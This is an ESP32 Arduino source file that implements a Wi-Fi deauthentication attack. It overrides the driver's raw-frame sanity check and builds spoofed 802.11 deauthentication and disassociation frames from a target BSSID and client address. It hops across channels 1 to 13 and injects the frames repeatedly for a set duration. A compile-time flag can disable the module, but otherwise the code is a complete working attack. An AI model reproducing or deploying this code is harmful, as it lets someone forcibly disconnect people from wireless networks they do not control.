
#include <Arduino.h>
#include "deauth.h"
#include "config.h"
#include <WiFi.h>
#include <esp_wifi.h>

// CRITICAL: Override WiFi driver sanity check to allow deauth frames
// This bypasses the ESP32's built-in restriction on 0xC0 frame types
extern "C" int ieee80211_raw_frame_sanity_check(int32_t arg, int32_t arg2, int32_t arg3){
    return 0;  // Always return 0 to allow any frame type
}

// Deauth module: inert when DISABLE_ATTACKS is set. Otherwise placeholders
// replicate the original behavior (kept here as guarded refactor only).

static bool deauthActive = false;
static uint32_t packetsSent = 0;
static uint8_t targetBSSID[6];
static uint8_t targetClientAddr[6];
static int targetChannel = 1;
static unsigned long attackStartTime = 0;
static unsigned long attackDuration = 30000;  // Default 30 seconds
static uint16_t sequenceNumber = 0;  // Sequence number for frames
static int currentHopChannel = 1;    // Current channel for hopping
static unsigned long lastChannelHop = 0;  // Last channel hop time

#include <string.h>

void deauth_startAttack(const uint8_t* bssid, const uint8_t* client, int channel, unsigned long duration) {
#if DISABLE_ATTACKS
  Serial.println("Deauth attack attempted but DISABLE_ATTACKS is set. Ignoring.");
  return;
#else
  // Check if in AP mode (can't deauth in AP mode)
  wifi_mode_t mode;
  esp_wifi_get_mode(&mode);
  if (mode == WIFI_MODE_AP || mode == WIFI_MODE_APSTA) {
    Serial.println("ERROR: Deauth not supported in AP mode!");
    Serial.println("ESP32 cannot send raw 802.11 frames while hosting AP.");
    Serial.println("Connect to phone hotspot for STA mode.");
    return;
  }
  
  // STA mode - need to start a temporary AP for raw frame injection
  Serial.println("✅ Starting deauth attack...");
  Serial.printf("⏱️  Duration: %lu seconds\n", duration / 1000);
  Serial.println("⚠️  Starting temporary AP for raw frame injection");
  
  // Disconnect from phone hotspot
  WiFi.disconnect(true);
  delay(100);
  
  // Start a hidden AP (no SSID broadcast) to enable WIFI_IF_AP interface
  // This doesn't actually host a network, just activates the AP interface
  WiFi.softAP("", "", channel, true);  // Empty SSID, no password, hidden
  delay(300);
  
  Serial.println("✅ AP interface active for frame injection");
  
  deauthActive = true;
  memcpy(targetBSSID, bssid, 6);
  memcpy(targetClientAddr, client, 6);
  targetChannel = channel;
  packetsSent = 0;
  attackStartTime = millis();
  attackDuration = duration;
  currentHopChannel = 1;  // Start hopping from channel 1
  lastChannelHop = 0;

  // Enable promiscuous mode and set initial channel
  esp_wifi_set_promiscuous(true);
  delay(100);
  esp_wifi_set_channel(currentHopChannel, WIFI_SECOND_CHAN_NONE);
  delay(100);

  Serial.printf("Deauth started: CH%d, Target: %02X:%02X:%02X:%02X:%02X:%02X\n", 
    channel, bssid[0], bssid[1], bssid[2], bssid[3], bssid[4], bssid[5]);
  Serial.println("🔀 Channel hopping enabled: 1-13");
  Serial.println("💡 After attack, reconnect to phone hotspot manually or reset ESP32");
#endif
}

#if 0
// legacy: original name sendDeauthFrame is retained in .ino. The module exposes
// deauth_sendFrame to avoid duplicate symbol with the original file.
#endif

void deauth_sendFrame() {
#if DISABLE_ATTACKS
  // Guarded: do nothing when attacks disabled
  return;
#else
  if (!deauthActive) return;

  // Channel hopping - change channel every 100ms to cover all channels
  if (millis() - lastChannelHop > 100) {
    currentHopChannel++;
    if (currentHopChannel > 13) currentHopChannel = 1;  // Channels 1-13 (2.4GHz)
    esp_wifi_set_channel(currentHopChannel, WIFI_SECOND_CHAN_NONE);
    lastChannelHop = millis();
  }

  // Send multiple frames for better success rate
  // Alternate between deauth (0xC0) and disassociate (0xA0)
  uint8_t packet[26] = {
    0xC0, 0x00,              // Frame type (will alternate)
    0x3A, 0x01,              // Duration
    0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,  // Destination (client)
    0x00,0x00,0x00,0x00,0x00,0x00,  // Source (AP/BSSID)
    0x00,0x00,0x00,0x00,0x00,0x00,  // BSSID
    0x00,0x00,               // Sequence number (will be set)
    0x07,0x00                // Reason code: Class 3 frame from non-associated STA
  };

  // Fill in addresses
  memcpy(&packet[4], targetClientAddr, 6);   // Destination
  memcpy(&packet[10], targetBSSID, 6);       // Source (AP)
  memcpy(&packet[16], targetBSSID, 6);       // BSSID
  
  // Set sequence number
  packet[22] = (sequenceNumber & 0x0F) << 4;
  packet[23] = (sequenceNumber & 0x0FF0) >> 4;
  sequenceNumber++;
  if (sequenceNumber > 0xFFF) sequenceNumber = 0;

  // Send deauth frame (0xC0)
  packet[0] = 0xC0;
  esp_wifi_80211_tx(WIFI_IF_AP, packet, sizeof(packet), false);
  
  // Also send disassociate frame (0xA0) - some devices respond better to this
  packet[0] = 0xA0;
  packet[22] = (sequenceNumber & 0x0F) << 4;
  packet[23] = (sequenceNumber & 0x0FF0) >> 4;
  sequenceNumber++;
  esp_wifi_80211_tx(WIFI_IF_AP, packet, sizeof(packet), false);
  
  packetsSent += 2;  // Sent 2 frames
#endif
}

#if 0
// legacy: original stopDeauthAttack remains in .ino.
#endif

void deauth_stopAttack() {
#if DISABLE_ATTACKS
  Serial.println("Stop deauth called but attacks disabled.");
  return;
#else
  deauthActive = false;
  esp_wifi_set_promiscuous(false);
  Serial.println("Deauth stopped. Packets sent: " + String(packetsSent));
  
  // Reconnect to phone hotspot
  Serial.println("🔄 Reconnecting to phone hotspot...");
  WiFi.begin(CLIENT_SSID, CLIENT_PASS);
  
  packetsSent = 0;
#endif
}

bool deauth_isActive() {
#if DISABLE_ATTACKS
  return false;
#else
  return deauthActive;
#endif
}

uint32_t deauth_getPacketsSent() {
#if DISABLE_ATTACKS
  return 0;
#else
  return packetsSent;
#endif
}

bool deauth_shouldAutoStop() {
#if DISABLE_ATTACKS
  return false;
#else
  if (!deauthActive) return false;
  return (millis() - attackStartTime) >= attackDuration;
#endif
}
